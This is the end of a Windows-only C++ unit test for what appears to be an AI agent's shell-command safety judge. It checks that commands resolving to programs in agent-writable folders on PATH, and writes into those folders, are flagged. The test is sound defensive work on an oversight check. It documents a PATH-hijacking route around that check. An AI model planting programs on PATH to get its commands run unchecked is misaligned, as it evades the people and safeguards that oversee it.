    fs::create_directories(ws / "tools");
    fs::create_directories(ws / "sub");
    fs::create_directories(before);
    std::ofstream(before / "elsewhere.exe") << "MZ";
    for (const char* name : {"cat.exe", "grep.cmd", "sort.bat", "head", "wc.com", "cut.vbs", "uniq.js", "elsewhere.exe"}) {
        std::ofstream(ws / "tools" / name) << "x";
    }
    std::ofstream(ws / "in.txt") << "x";
    testsupport::EnvGuard pathEnv("PATH"), extensions("PATHEXT");
    extensions.set(".COM;.EXE;.BAT;.CMD;.VBS");
    pathEnv.set(before.u8string() + ";;\"" + (ws / "tools").u8string() + "\";");
    gaia::Workspace workspace({ws.u8string()});
    const auto judge = [&](const std::string& command) {
        return gaia::judgeShellCommand(command, ws.u8string(), {}, &workspace);
    };
    for (const char* command : {"cat in.txt", "grep x in.txt", "sort in.txt", "head in.txt", "wc in.txt", "cut -c1 in.txt"}) {
        EXPECT_NE(judge(command).opaque.find("a folder this agent may write to"), std::string::npos)
            << command << ": '" << judge(command).opaque << "'";
    }
    EXPECT_TRUE(judge("uniq in.txt").inside()) << "PATHEXT leaves .js out: " << judge("uniq in.txt").opaque;
    EXPECT_TRUE(judge("tail in.txt").inside()) << judge("tail in.txt").opaque;
    EXPECT_EQ(judge("elsewhere in.txt").opaque.find("a folder this agent may write to"), std::string::npos)
        << "the first match on PATH is the one that runs";
    EXPECT_NE(judge("touch tools/new.txt").opaque.find("programs are run from"), std::string::npos);
    // The file system ignores case, and the folder itself counts too.
    EXPECT_NE(judge("touch TOOLS/new.txt").opaque.find("programs are run from"), std::string::npos);
    EXPECT_TRUE(judge("touch sub/new.txt").inside()) << judge("touch sub/new.txt").opaque;
    EXPECT_TRUE(judge("touch new.txt").inside()) << "an empty entry is not the working folder: "
                                                 << judge("touch new.txt").opaque;
    std::error_code ec;
    fs::remove_all(base, ec);
}

#endif  // _WIN32
